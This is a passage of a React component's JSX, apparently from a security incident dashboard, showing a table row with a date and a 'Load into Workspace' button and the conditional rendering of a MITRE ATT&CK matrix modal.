                  <td className="px-6 py-4 font-mono text-[#657370] text-[11px]">
                    {new Date(inc.created_at).toLocaleDateString()}
                  </td>
                  <td className="px-6 py-4 text-right">
                    <button
                      onClick={() => {
                        setActiveTab('workspace');
                        showToast('info', 'Case Loaded', `Inspecting ${inc.id} in active deliberation.`);
                      }}
                      className="text-[#48B9AD] font-semibold hover:underline cursor-pointer"
                    >
                      Load into Workspace →
                    </button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      )}

      {/* MITRE ATT&CK Matrix Modal */}
      {showMitreModal && <MitreMatrixModal onClose={() => setShowMitreModal(false)} />}
    </div>
  );
}
